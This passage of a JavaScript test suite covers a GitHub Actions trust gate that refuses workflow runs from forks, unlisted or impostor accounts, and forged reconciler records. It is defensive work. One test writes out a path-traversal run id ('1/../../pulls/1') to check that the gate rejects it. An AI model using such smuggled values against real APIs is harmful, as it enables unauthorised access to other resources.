  ["the relay has no pull_requests", { ...RELAY, pull_requests: undefined }],
  ["the relay ran at an older head", { ...RELAY, head_sha: BASE_SHA }],
  ["the relay ran on a fork's head", { ...RELAY, head_repository: { id: 2, full_name: "stranger/claude-code-plugins" } }],
  ["a review-comment run of another workflow", { ...RELAY, path: ".github/workflows/copy.yml" }],
  ["a review-comment run of a review workflow", { ...RELAY, path: REVIEW_WORKFLOW }],
]) {
  test(`workflow_run dispatcher: relay refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(runDispatcherRoutes({ dispatcher: { status: "completed" }, upstream }));
    assert.deepEqual(await relayDispatched({ github, ...options }), STOPPED("untrusted-actor"));
  });
}

test("workflow_run dispatcher: naming a relay leaves a review run's terms unchanged", async () => {
  assert.deepEqual(await relayDispatched({ github: fakeGitHub(runDispatcherRoutes()) }), PROCEED);
  const unlisted = { actor: STRANGER_USER, triggering_actor: STRANGER_USER };
  assert.deepEqual(
    await relayDispatched({ github: fakeGitHub(runDispatcherRoutes({ dispatcher: { status: "completed" }, upstream: unlisted })) }),
    STOPPED("untrusted-actor"),
  );
});

const upstreamAttemptRouteAt = (n) => `GET /repos/${REPOSITORY}/actions/runs/${UPSTREAM_RUN_ID}/attempts/${n}`;
const upstreamRecordAt = (n) => `reconcile-rerun-${UPSTREAM_RUN_ID}-${n}-${HEAD_SHA}`;
const upstreamRecordRouteAt = (n) =>
  `GET /repos/${REPOSITORY}/actions/artifacts?name=${upstreamRecordAt(n)}&per_page=100&page=1`;

function rerunUpstreamRoutes({ at = 2, upstream = {}, reconciler = {}, artifacts, recordAt = {} } = {}) {
  const rerun = { run_attempt: at, ...upstream, triggering_actor: ACTIONS_BOT };
  return {
    ...runDispatcherRoutes({ dispatcher: { status: "completed" }, upstream: rerun }),
    [upstreamAttemptRouteAt(at)]: { ...UPSTREAM, ...rerun, run_started_at: "2026-10-19T19:04:45Z" },
    [upstreamRecordRouteAt(at)]: artifacts ?? listing(rerunRecord({ name: upstreamRecordAt(at), ...recordAt })),
    [reconcilerRoute]: reconcilerRun(reconciler),
    [reconcilerCompare]: { status: "ahead" },
  };
}

const rerunDispatched = (options) => runDispatched({ reconcilerWorkflow: RECONCILER_WORKFLOW, ...options });

test("workflow_run dispatcher: a review re-run the reconciler recorded proceeds", async () => {
  const github = fakeGitHub(rerunUpstreamRoutes());
  assert.deepEqual(await rerunDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(upstreamRecordRouteAt(2)));
  assert.ok(github.calls.includes(reconcilerCompare));
});

for (const [label, routes, options = {}] of [
  ["no record vouches for it", { artifacts: listing() }],
  ["its record is from a run of another workflow", { reconciler: { path: ".github/workflows/copy.yml" } }],
  ["its record is from a run off the default branch", { reconciler: { head_branch: "feat/forged" } }],
  ["its record was created after the re-run started", { recordAt: { created_at: "2026-10-19T19:04:50Z" } }],
  ["it is attempt 4, past the reconciler's cap", { at: 4 }],
  ["its actor is unlisted", { upstream: { actor: STRANGER_USER } }],
  ["the gate names no reconciler workflow", {}, { reconcilerWorkflow: "" }],
]) {
  test(`workflow_run dispatcher: a github-actions[bot] review re-run is refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(rerunUpstreamRoutes(routes));
    assert.deepEqual(await rerunDispatched({ github, ...options }), STOPPED("untrusted-actor"));
  });
}

test("workflow_run dispatcher: a relay re-run by github-actions[bot] stays refused under a reconciler record", async () => {
  const github = fakeGitHub(rerunUpstreamRoutes({ upstream: RELAY }));
  assert.deepEqual(
    await rerunDispatched({ github, runDispatcherRelay: RELAY_WORKFLOW }),
    STOPPED("untrusted-actor"),
  );
  assert.ok(!github.calls.includes(upstreamRecordRouteAt(2)));
});

const REFINE_WORKFLOW = ".github/workflows/pr-refine.yml";
const PR_HEAD_COMPARE = `GET /repos/${REPOSITORY}/compare/${HEAD_SHA}...${TIP_SHA}`;
const prEntry = (overrides = {}) => ({
  id: 3001,
  number: 42,
  head: { ref: "feat/lane-probe", sha: HEAD_SHA, repo: { id: 1, name: "claude-code-plugins" } },
  base: { ref: "main", sha: BASE_SHA, repo: { id: 1, name: "claude-code-plugins" } },
  ...overrides,
});
const TARGET_DISPATCHER = {
  event: "pull_request_target",
  head_branch: "feat/lane-probe",
  head_sha: HEAD_SHA,
  actor: LANES_BOT,
  triggering_actor: LANES_BOT,
  pull_requests: [prEntry()],
};
const targetRecord = (name = `pr-unblock-target-dispatched-${DISPATCHER_HEAD}-${SELF_RUN_ID}`) =>
  listing(record({ name }));
const targetRoutes = ({ dispatcher = {}, artifacts = targetRecord(), ...rest } = {}) =>
  dispatcherRoutes({
    dispatcher: { ...TARGET_DISPATCHER, ...dispatcher },
    self: { path: REFINE_WORKFLOW, name: "pr-refine" },
    artifacts,
    ...rest,
  });
const targetDispatched = (options) =>
  dispatched({ dispatchedWorkflow: REFINE_WORKFLOW, lanesAppId: String(LANES_BOT.id), ...options });

test("pull_request_target dispatcher: a pr-refine.yml run proceeds, and only the recorded commit is compared", async () => {
  const github = fakeGitHub(targetRoutes());
  assert.deepEqual(await targetDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(compareRoute), "the recorded commit is compared with the tip");
  assert.ok(!github.calls.includes(PR_HEAD_COMPARE), "the run's head_sha, the PR head, is never compared");
});

test("pull_request_target dispatcher: a listed human's event proceeds", async () => {
  const github = fakeGitHub(targetRoutes({ dispatcher: { actor: KYLE, triggering_actor: KYLE } }));
  assert.deepEqual(await targetDispatched({ github }), PROCEED);
});

test("pull_request_target dispatcher: with two records on the run, the one naming this run vouches, and another run's alone does not", async () => {
  const other = record({ name: `pr-unblock-target-dispatched-${DISPATCHER_HEAD}-38155580530` });
  const own = record({ name: `pr-unblock-target-dispatched-${DISPATCHER_HEAD}-${SELF_RUN_ID}` });
  assert.deepEqual(await targetDispatched({ github: fakeGitHub(targetRoutes({ artifacts: listing(other, own) })) }), PROCEED);
  const onlyOther = fakeGitHub(targetRoutes({ dispatcher: { status: "completed" }, artifacts: listing(other, other) }));
  assert.deepEqual(await targetDispatched({ github: onlyOther }), STOPPED("untrusted-actor"));
});

test("pull_request_target dispatcher: the matching entry may follow another PR's", async () => {
  const github = fakeGitHub(targetRoutes({ dispatcher: { pull_requests: [prEntry({ number: 43 }), prEntry()] } }));
  assert.deepEqual(await targetDispatched({ github }), PROCEED);
});

test("pull_request_target dispatcher: a recorded commit off the default branch refuses even when the PR head is on it", async () => {
  const github = fakeGitHub({ ...targetRoutes({ compare: { status: "diverged" } }), [PR_HEAD_COMPARE]: { status: "ahead" } });
  assert.deepEqual(await targetDispatched({ github }), STOPPED("untrusted-actor"));
});

test("pull_request_target dispatcher: a push-form record naming a short commit refuses even where that commit is on main", async () => {
  const github = fakeGitHub({
    ...targetRoutes({ dispatcher: { status: "completed" }, artifacts: targetRecord(`pr-unblock-dispatched-4444444-${SELF_RUN_ID}`) }),
    [`GET /repos/${REPOSITORY}/compare/4444444...${TIP_SHA}`]: { status: "ahead" },
  });
  assert.deepEqual(await targetDispatched({ github }), STOPPED("untrusted-actor"));
});

test("pull_request_target dispatcher: a pr-unblock-fix-ci.yml run refuses, whatever dispatched-workflow says", async () => {
  const github = fakeGitHub({ ...targetRoutes(), [selfRoute]: fixture("api-run-self.json") });
  assert.deepEqual(await targetDispatched({ github, dispatchedWorkflow: DISPATCHED_WORKFLOW }), STOPPED("untrusted-actor"));
});

test("pull_request_target dispatcher: a payload with no repository id refuses entries with no repo ids", async () => {
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  delete event.repository.id;
  const bare = prEntry({ head: { ref: "feat/lane-probe", repo: {} }, base: { ref: "main", repo: {} } });
  const github = fakeGitHub(targetRoutes({ dispatcher: { pull_requests: [bare] } }));
  assert.deepEqual(await targetDispatched({ github, event }), STOPPED("untrusted-actor"));
});

const STRANGER_ACTOR = { login: "stranger", id: 999, type: "User" };
const FORK = { id: 2, name: "claude-code-plugins" };
for (const [label, overrides, options = {}] of [
  ["its head repository is a fork", { dispatcher: { head_repository: { id: 2, full_name: "stranger/claude-code-plugins" } } }],
  ["its entry names another PR", { dispatcher: { pull_requests: [prEntry({ number: 43 })] } }],
  ["its entry's base is another branch", {
    dispatcher: { pull_requests: [prEntry({ base: { ref: "feat/stack-parent", repo: { id: 1 } } })] },
  }],
  ["its entry's base is another repository", { dispatcher: { pull_requests: [prEntry({ base: { ref: "main", repo: FORK } })] } }],
  ["its entry's head is another repository", {
    dispatcher: { pull_requests: [prEntry({ head: { ref: "feat/lane-probe", repo: FORK } })] },
  }],
  ["its entry's head ref is not the run's head_branch", {
    dispatcher: { pull_requests: [prEntry({ head: { ref: "feat/other", repo: { id: 1 } } })] },
  }],
  ["it names no head_branch and its entry no head ref", {
    dispatcher: { head_branch: undefined, pull_requests: [prEntry({ head: { repo: { id: 1 } } })] },
  }],
  ["its pull_requests is empty", { dispatcher: { pull_requests: [] } }],
  ["it has no pull_requests", { dispatcher: { pull_requests: undefined } }],
  ["no one entry holds every term", {
    dispatcher: {
      pull_requests: [
        prEntry({ head: { ref: "feat/other", repo: { id: 1 } } }),
        prEntry({ number: 43 }),
      ],
    },
  }],
  ["an unlisted account started it", { dispatcher: { actor: STRANGER_ACTOR } }],
  ["an unlisted account triggered it", { dispatcher: { triggering_actor: STRANGER_ACTOR } }],
  ["github-actions[bot] started it", { dispatcher: { actor: ACTIONS_BOT, triggering_actor: ACTIONS_BOT } }],
  ["its re-run attempt was triggered by the lanes App", { dispatcher: { run_attempt: 2 } }],
  ["it is another workflow's run", { dispatcher: { path: ".github/workflows/ci.yml" } }],
  ["its record has the push dispatcher's name", { artifacts: targetRecord(`pr-unblock-dispatched-${SELF_RUN_ID}`) }],
  ["its record has the workflow_run dispatcher's name", {
    artifacts: targetRecord(`pr-feedback-dispatched-${UPSTREAM_RUN_ID}-${SELF_RUN_ID}`),
  }],
  ["its record names another run", { artifacts: targetRecord(`pr-unblock-target-dispatched-${DISPATCHER_HEAD}-38155580530`) }],
  ["its record names a short commit", { artifacts: targetRecord(`pr-unblock-target-dispatched-4444444-${SELF_RUN_ID}`) }],
  ["the lanes App id is not passed", {}, { lanesAppId: "" }],
  ["a later job passes an expected upstream head", {}, { expectedUpstreamHead: HEAD_SHA }],
]) {
  test(`pull_request_target dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(targetRoutes({ ...overrides, dispatcher: { status: "completed", ...overrides.dispatcher } }));
    assert.deepEqual(await targetDispatched({ github, ...options }), STOPPED("untrusted-actor"));
  });
}

for (const [label, routes, options] of [
  ["a push dispatcher", dispatcherRoutes({ dispatcher: { status: "completed" }, artifacts: targetRecord() }), {}],
  ["a workflow_run dispatcher", runDispatcherRoutes({ dispatcher: { status: "completed" }, artifacts: targetRecord() }), {
    runDispatcherWorkflow: RUN_DISPATCHER_WORKFLOW,
    runDispatcherUpstreams: UPSTREAMS,
    lanesAppId: String(LANES_BOT.id),
  }],
]) {
  test(`pull_request_target record: refused with untrusted-actor on ${label}`, async () => {
    assert.deepEqual(await dispatched({ github: fakeGitHub(routes), ...options }), STOPPED("untrusted-actor"));
  });
}

const GATED_SHA = "9".repeat(40);
const afterRoute = `GET /repos/${REPOSITORY}/compare/${GATED_SHA}...${HEAD_SHA}`;
const WEB_FLOW = { login: "web-flow", id: 19864447, type: "User" };
const laneCommit = (overrides = {}) => ({
  sha: "8".repeat(40),
  author: LANES_BOT,
  committer: WEB_FLOW,
  commit: { committer: { date: "2026-10-11T12:30:00Z" }, verification: { verified: true, reason: "valid" } },
  ...overrides,
});
const range = (...commits) => ({ status: "ahead", total_commits: commits.length, commits });
const afterRoutes = (compare, upstream = {}) =>
  fakeGitHub({ ...runDispatcherRoutes({ upstream: { head_sha: GATED_SHA, ...upstream } }), [afterRoute]: compare });

test("expected upstream head: a PR head still at the gated head proceeds with no range read", async () => {
  const github = fakeGitHub(runDispatcherRoutes());
  assert.deepEqual(await runDispatched({ github, expectedUpstreamHead: HEAD_SHA }), PROCEED);
});

for (const [label, upstream, expectedUpstreamHead] of [
  ["the upstream reviewed another head than the gated one", { head_sha: BASE_SHA }, GATED_SHA],
  ["the gated head is not a SHA", {}, "main"],
]) {
  test(`expected upstream head: refused with untrusted-actor when ${label}, even at the pushed commit`, async () => {
    const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })), upstream);
    assert.deepEqual(await runDispatched({ github, expectedUpstreamHead, pushedCommit: HEAD_SHA }), STOPPED("untrusted-actor"));
  });
}

test("pushed commit: a verified lanes App commit that is not the pushed commit is refused", async () => {
  const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })));
  assert.deepEqual(
    await runDispatched({ github, expectedUpstreamHead: GATED_SHA, pushedCommit: "7".repeat(40) }),
    STOPPED("untrusted-actor"),
  );
});

test("pushed commit: none passed, a head moved by a verified lanes App commit is refused", async () => {
  const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })));
  assert.deepEqual(await runDispatched({ github, expectedUpstreamHead: GATED_SHA }), STOPPED("untrusted-actor"));
  assert.deepEqual(await runDispatched({ github, expectedUpstreamHead: GATED_SHA, pushedCommit: "" }), STOPPED("untrusted-actor"));
});

test("pushed commit: a PR head equal to the pushed commit proceeds", async () => {
  const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })));
  assert.deepEqual(await runDispatched({ github, expectedUpstreamHead: GATED_SHA, pushedCommit: HEAD_SHA }), PROCEED);
});

test("pushed commit: a PR head still at the gated head proceeds whether or not a push is named", async () => {
  const github = fakeGitHub(runDispatcherRoutes());
  assert.deepEqual(await runDispatched({ github, expectedUpstreamHead: HEAD_SHA, pushedCommit: "7".repeat(40) }), PROCEED);
});

test("pushed commit: refused when it is not a SHA or rides without an expected upstream head", async () => {
  const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })));
  assert.deepEqual(
    await runDispatched({ github, expectedUpstreamHead: GATED_SHA, pushedCommit: "A".repeat(40) }),
    STOPPED("untrusted-actor"),
  );
  assert.ok(!github.calls.includes(upstreamRoute), "refused before the upstream read");
  assert.deepEqual(await runDispatched({ github: fakeGitHub(runDispatcherRoutes()), pushedCommit: HEAD_SHA }), STOPPED("untrusted-actor"));
});

const pullAt = (sha) => {
  const pull = fixture("api-pull-42.json");
  pull.head.sha = sha;
  return pull;
};

test("expected upstream head: a pulls read lagging the branch ref is re-read until it shows the pushed head", async () => {
  const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })));
  github.routes[pullRoute] = inTurn(pullAt(GATED_SHA), pullAt(GATED_SHA), pullAt(HEAD_SHA));
  const sleep = fakeSleep();
  const outputs = await runDispatched({ github, expectedUpstreamHead: GATED_SHA, pushedCommit: HEAD_SHA, sleep });
  assert.equal(outputs["head-sha"], HEAD_SHA);
  assert.deepEqual(outputs, PROCEED);
  assert.deepEqual(sleep.waits, [5000, 10_000]);
});

test("expected upstream head: a pulls read that never reaches the branch ref stops with head-lag", async () => {
  const github = afterRoutes(range(laneCommit({ sha: HEAD_SHA })));
  github.routes[pullRoute] = pullAt(GATED_SHA);
  const sleep = fakeSleep();
  assert.deepEqual(
    await runDispatched({ github, expectedUpstreamHead: GATED_SHA, pushedCommit: HEAD_SHA, sleep }),
    STOPPED("head-lag"),
  );
  assert.deepEqual(sleep.waits, [5000, 10_000, 20_000, 25_000]);
});

const lagDispatch = (routes, sleep) =>
  gate({
    eventName: "workflow_dispatch",
    event: fixture("event-workflow-dispatch.json"),
    github: fakeGitHub(routes),
    prNumber: "42",
    sleep,
  });

test("workflow_dispatch: a branch ref read failing other than 404 stops with no-pr and no wait", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch(
    { [pullRoute]: fixture("api-pull-42.json"), [HEAD_REF_ROUTE]: new GitHubError(500, "ref") },
    sleep,
  );
  assert.deepEqual(outputs, STOPPED("no-pr"));
  assert.deepEqual(sleep.waits, []);
});

test("workflow_dispatch: a missing branch ref waits the whole schedule, then stops with head-lag", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch(
    { [pullRoute]: fixture("api-pull-42.json"), [HEAD_REF_ROUTE]: new GitHubError(404, "ref") },
    sleep,
  );
  assert.deepEqual(outputs, STOPPED("head-lag"));
  assert.deepEqual(sleep.waits, [5000, 10_000, 20_000, 25_000]);
});

test("workflow_dispatch: a pulls re-read that fails stops with no-pr", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch(
    { [pullRoute]: inTurn(pullAt(GATED_SHA), new GitHubError(500, "pulls")) },
    sleep,
  );
  assert.deepEqual(outputs, STOPPED("no-pr"));
  assert.deepEqual(sleep.waits, [5000]);
});

test("expected upstream head: refused on a push dispatcher and on a human's own dispatch", async () => {
  assert.deepEqual(
    await runDispatched({ github: fakeGitHub(dispatcherRoutes()), expectedUpstreamHead: HEAD_SHA }),
    STOPPED("untrusted-actor"),
  );
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  event.sender = KYLE;
  assert.deepEqual(
    await runDispatched({ github: fakeGitHub(runDispatcherRoutes()), event, expectedUpstreamHead: HEAD_SHA }),
    STOPPED("untrusted-actor"),
  );
});

test("workflow_run dispatcher: refused when the gate names no workflow_run dispatcher", async () => {
  const github = fakeGitHub(runDispatcherRoutes());
  assert.deepEqual(
    await runDispatched({ github, runDispatcherWorkflow: "" }),
    STOPPED("untrusted-actor"),
  );
  assert.ok(!github.calls.includes(upstreamRoute));
});

test("workflow_run dispatcher: refused when the gate names no upstream workflows", async () => {
  const github = fakeGitHub(runDispatcherRoutes());
  assert.deepEqual(
    await runDispatched({ github, runDispatcherUpstreams: "" }),
    STOPPED("untrusted-actor"),
  );
});

test("workflow_run dispatcher: the feedback dispatcher's path on a push run is refused", async () => {
  const github = fakeGitHub(
    runDispatcherRoutes({ dispatcher: { event: "push" }, artifacts: listing(record()) }),
  );
  assert.deepEqual(await runDispatched({ github }), STOPPED("untrusted-actor"));
});

test("workflow_run dispatcher: the push dispatcher still proceeds with both configured", async () => {
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await runDispatched({ github }), PROCEED);
  assert.ok(!github.calls.includes(upstreamRoute));
});

test("workflow_run dispatcher: a listed human's own dispatch is unchanged", async () => {
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  event.sender = KYLE;
  const github = fakeGitHub(runDispatcherRoutes({ self: { triggering_actor: KYLE } }));
  assert.deepEqual(
    await runDispatched({ github, event, triggeringActor: "kyle-sexton" }),
    PROCEED,
  );
  assert.deepEqual(github.calls, [pullRoute, HEAD_REF_ROUTE, selfRoute]);
});

const prPaths = {
  pull_request: () => ({ eventName: "pull_request", event: fixture("event-pull-request.json") }),
  workflow_dispatch: () => ({
    eventName: "workflow_dispatch",
    event: fixture("event-workflow-dispatch.json"),
    prNumber: "42",
    github: fakeGitHub({ [pullRoute]: fixture("api-pull-42.json") }),
  }),
  workflow_run: () => ({
    eventName: "workflow_run",
    event: fixture("event-workflow-run.json"),
    github: fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] }),
  }),
};

for (const [name, path_] of Object.entries(prPaths)) {
  test(`re-runner by id: ${name}, a listed login held by another id stops`, async () => {
    assert.deepEqual(await gate({ ...path_(), rerunner: IMPOSTOR }), STOPPED("untrusted-rerunner"));
  });

  test(`re-runner by id: ${name}, a listed id proceeds whatever its login`, async () => {
    const args = path_();
    args.github ??= fakeGitHub({});
    assert.deepEqual(
      await gate({ ...args, triggeringActor: "kyle-renamed", rerunner: { ...USERS["kyle-sexton"], login: "kyle-renamed" } }),
      PROCEED,
    );
    assert.ok(args.github.calls.includes(OWN_ROUTE));
  });

  test(`re-runner by id: ${name}, a failed own-run read stops`, async () => {
    assert.deepEqual(
      await gate({ ...path_(), ownRun: new GitHubError(403, OWN_ROUTE) }),
      STOPPED("untrusted-rerunner"),
    );
  });
}

const actorPaths = {
  workflow_dispatch: () => ({}),
  push: () => ({ eventName: "push", event: { sender: STRANGER } }),
  issues: () => ({ eventName: "issues", requireKind: "human" }),
};

for (const [name, path_] of Object.entries(actorPaths)) {
  test(`re-runner by id: actor-only ${name}, a listed login held by another id stops`, async () => {
    const { outputs, calls } = await actorOnly({ ...path_(), rerunner: IMPOSTOR });
    assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
    assert.deepEqual(calls, [OWN_ROUTE]);
  });

  test(`re-runner by id: actor-only ${name}, a failed own-run read stops`, async () => {
    const { outputs } = await actorOnly({ ...path_(), ownRun: new GitHubError(403, OWN_ROUTE) });
    assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
  });
}

test("re-runner by id: app-label, the App's login held by another id stops", async () => {
  const { outputs } = await appLabel({ rerunner: { ...LANES_APP, id: 9999003 } });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: app-label, a human's login held by another id stops", async () => {
  const { outputs } = await appLabel({ triggeringActor: "kyle-sexton", rerunner: IMPOSTOR });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: app-label, the App as re-runner must still be on the list", async () => {
  const list = writeJson("no-app.json", {
    version: 1,
    actors: [{ id: 153232337, login: "kyle-sexton", kind: "human" }],
  });
  const { outputs } = await appLabel({ list });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: app-label, a failed own-run read stops", async () => {
  const { outputs } = await appLabel({ ownRun: new GitHubError(403, OWN_ROUTE) });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: the admit inputs admit a listed human's or the App's agent-ready label", async () => {
  assert.deepEqual(await appLabel({ sender: KYLE, triggeringActor: "kyle-sexton", deniedActorIds: "" }), {
    outputs: ACTORS_OK,
    calls: [OWN_ROUTE],
  });
  assert.deepEqual(await appLabel({ deniedActorIds: "" }), { outputs: ACTORS_OK, calls: [OWN_ROUTE] });
  const { outputs } = await appLabel({ sender: STRANGER, triggeringActor: "stranger", deniedActorIds: "" });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

const malformed = {
  "a non-object body": null,
  "an array body": [],
  "no triggering_actor": { id: Number(OWN_RUN_ID), run_attempt: 1 },
  "a string triggering_actor id": {
    id: Number(OWN_RUN_ID),
    run_attempt: 1,
    triggering_actor: { ...USERS["kyle-sexton"], id: "153232337" },
  },
  "another run's id": { id: 39000000002, run_attempt: 1, triggering_actor: USERS["kyle-sexton"] },
  "another attempt": { id: Number(OWN_RUN_ID), run_attempt: 2, triggering_actor: USERS["kyle-sexton"] },
};

for (const [label, ownRun] of Object.entries(malformed)) {
  test(`re-runner by id: a run record with ${label} stops`, async () => {
    assert.deepEqual(
      await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ownRun }),
      STOPPED("untrusted-rerunner"),
    );
    const { outputs } = await actorOnly({ ownRun });
    assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
  });
}

for (const [label, ids] of [
  ["no run id", { runId: "" }],
  ["a malformed run id", { runId: "1/../../pulls/1" }],
  ["no run attempt", { runAttempt: "" }],
]) {
  test(`re-runner by id: ${label} stops before any read`, async () => {
    const github = fakeGitHub({});
    assert.deepEqual(
      await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), github, ...ids }),
      STOPPED("untrusted-rerunner"),
    );
    assert.deepEqual(github.calls, []);
  });
}

const CI_RERUN_ID = 39310000010;
const CI_RERUN_RECORD = `reconcile-rerun-${CI_RERUN_ID}-2-${HEAD_SHA}`;
const upstreamAttemptRoute = `GET /repos/${REPOSITORY}/actions/runs/${CI_RERUN_ID}/attempts/2`;
const upstreamArtifactsRoute = `GET /repos/${REPOSITORY}/actions/artifacts?name=${CI_RERUN_RECORD}&per_page=100&page=1`;
const artifactsByName = (name) => `GET /repos/${REPOSITORY}/actions/artifacts?name=${name}&per_page=100&page=1`;

function upstreamRerunEvent(overrides = {}) {
  const event = rerunEvent();
  event.workflow_run = { ...event.workflow_run, id: CI_RERUN_ID, run_attempt: 2, triggering_actor: ACTIONS_BOT, ...overrides };
  return event;
}

function upstreamRoutes({ attempt = {}, artifacts = listing(rerunRecord({ name: CI_RERUN_RECORD })), extra = {} } = {}) {
  return {
    [commitPulls]: [fixture("api-pull-42.json")],
    [upstreamAttemptRoute]: lostAttempt({ id: CI_RERUN_ID, name: "pr-require-checks", path: ".github/workflows/pr-require-checks.yml", event: "pull_request", head_branch: "feat/lane-probe", head_sha: HEAD_SHA, ...attempt }),
    [upstreamArtifactsRoute]: artifacts,
    [reconcilerRoute]: reconcilerRun(),
    [tipRoute]: TIP_REF,
    [reconcilerCompare]: { status: "ahead" },
    ...extra,
  };
}

const upstreamRerun = ({ github, event = upstreamRerunEvent(), ...rest }) =>
  gate({ eventName: "workflow_run", event, github, reconcilerWorkflow: RECONCILER_WORKFLOW, ...rest });

test("upstream re-run: a CI attempt 2 by github-actions[bot] with the reconciler's record proceeds", async () => {
  const github = fakeGitHub(upstreamRoutes());
  assert.deepEqual(await upstreamRerun({ github }), PROCEED);
  assert.ok(github.calls.includes(upstreamAttemptRoute));
  assert.ok(github.calls.includes(upstreamArtifactsRoute));
  assert.ok(github.calls.includes(OWN_ROUTE));
});

test("upstream re-run: with no record the bot stays an untrusted actor after one re-read", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(upstreamRoutes({ artifacts: listing() }));
  assert.deepEqual(await upstreamRerun({ github, sleep }), STOPPED("untrusted-actor"));
  assert.equal(github.calls.filter((call) => call === upstreamArtifactsRoute).length, 2);
  assert.deepEqual(sleep.waits, [5000]);
});

for (const [label, name] of [
  ["another run id", `reconcile-rerun-${CI_RERUN_ID + 1}-2-${HEAD_SHA}`],
  ["another head SHA", `reconcile-rerun-${CI_RERUN_ID}-2-${LOST_HEAD}`],
]) {
  test(`upstream re-run: a record for ${label} refuses with untrusted-actor`, async () => {
    const github = fakeGitHub(upstreamRoutes({ artifacts: listing(), extra: { [artifactsByName(name)]: listing(rerunRecord({ name })) } }));
    assert.deepEqual(await upstreamRerun({ github }), STOPPED("untrusted-actor"));
    assert.ok(!github.calls.includes(artifactsByName(name)));
  });
}

test("upstream re-run: a CI attempt 3 by github-actions[bot] with the reconciler's attempt-3 record proceeds", async () => {
  const name = `reconcile-rerun-${CI_RERUN_ID}-3-${HEAD_SHA}`;
  const attempt3 = `GET /repos/${REPOSITORY}/actions/runs/${CI_RERUN_ID}/attempts/3`;
  const github = fakeGitHub(
    upstreamRoutes({
      artifacts: listing(),
      extra: {
        [attempt3]: lostAttempt({ id: CI_RERUN_ID, name: "pr-require-checks", path: ".github/workflows/pr-require-checks.yml", event: "pull_request", head_branch: "feat/lane-probe", head_sha: HEAD_SHA, run_attempt: 3 }),
        [artifactsByName(name)]: listing(rerunRecord({ name })),
      },
    }),
  );
  assert.deepEqual(await upstreamRerun({ github, event: upstreamRerunEvent({ run_attempt: 3 }) }), PROCEED);
  assert.ok(github.calls.includes(attempt3));
  assert.ok(github.calls.includes(artifactsByName(name)));
  assert.ok(!github.calls.includes(upstreamArtifactsRoute));
});

for (const [label, reconciler] of [
  ["is another workflow", { path: ".github/workflows/pr-merge.yml" }],
  ["was dispatched by an unlisted user", { event: "workflow_dispatch", actor: STRANGER }],
]) {
  test(`upstream re-run: at attempt 3, refused when the recording run ${label}`, async () => {
    const name = `reconcile-rerun-${CI_RERUN_ID}-3-${HEAD_SHA}`;
    const github = fakeGitHub(
      upstreamRoutes({
        artifacts: listing(),
        extra: {
          [`GET /repos/${REPOSITORY}/actions/runs/${CI_RERUN_ID}/attempts/3`]: lostAttempt({ id: CI_RERUN_ID, name: "pr-require-checks", path: ".github/workflows/pr-require-checks.yml", event: "pull_request", head_branch: "feat/lane-probe", head_sha: HEAD_SHA, run_attempt: 3 }),
          [artifactsByName(name)]: listing(rerunRecord({ name })),
          [reconcilerRoute]: reconcilerRun(reconciler),
        },
      }),
    );
    assert.deepEqual(await upstreamRerun({ github, event: upstreamRerunEvent({ run_attempt: 3 }) }), STOPPED("untrusted-actor"));
    assert.ok(github.calls.includes(artifactsByName(name)));
  });
}

for (const runAttempt of [1, 4]) {
  test(`upstream re-run: github-actions[bot] at attempt ${runAttempt} refuses and reads no record`, async () => {
    const github = fakeGitHub(upstreamRoutes());
    assert.deepEqual(await upstreamRerun({ github, event: upstreamRerunEvent({ run_attempt: runAttempt }) }), STOPPED("untrusted-actor"));
    assert.deepEqual(github.calls, [commitPulls]);
  });
}

test("upstream re-run: without reconciler-workflow the bot refuses and reads no record", async () => {
  const github = fakeGitHub(upstreamRoutes());
  assert.deepEqual(await upstreamRerun({ github, reconcilerWorkflow: "" }), STOPPED("untrusted-actor"));
  assert.deepEqual(github.calls, [commitPulls]);
});

for (const [label, change] of [
  ["the upstream run's actor", (event) => (event.workflow_run.actor = STRANGER)],
  ["the sender", (event) => (event.sender = STRANGER)],
]) {
  test(`upstream re-run: a record does not vouch for an unlisted ${label.replace(/^the /, "")}`, async () => {
    const event = upstreamRerunEvent();
    change(event);
    const github = fakeGitHub(upstreamRoutes());
    assert.deepEqual(await upstreamRerun({ github, event }), STOPPED("untrusted-actor"));
    assert.ok(!github.calls.includes(upstreamArtifactsRoute));
  });
}

test("upstream re-run: an attempt GitHub reports was started by someone else refuses", async () => {
  const github = fakeGitHub(upstreamRoutes({ attempt: { triggering_actor: KYLE } }));
  assert.deepEqual(await upstreamRerun({ github }), STOPPED("untrusted-actor"));
});

test("upstream re-run: a record does not vouch for an unlisted re-runner of this run", async () => {
  const github = fakeGitHub(upstreamRoutes());
  assert.deepEqual(await upstreamRerun({ github, runAttempt: "2", rerunner: STRANGER }), STOPPED("untrusted-rerunner"));
});

const CI_STATUS_RERUN_WORKFLOW = ".github/workflows/pr-dispatch-feedback.yml";
const DISPATCH_RUN_ID = 39330000001;
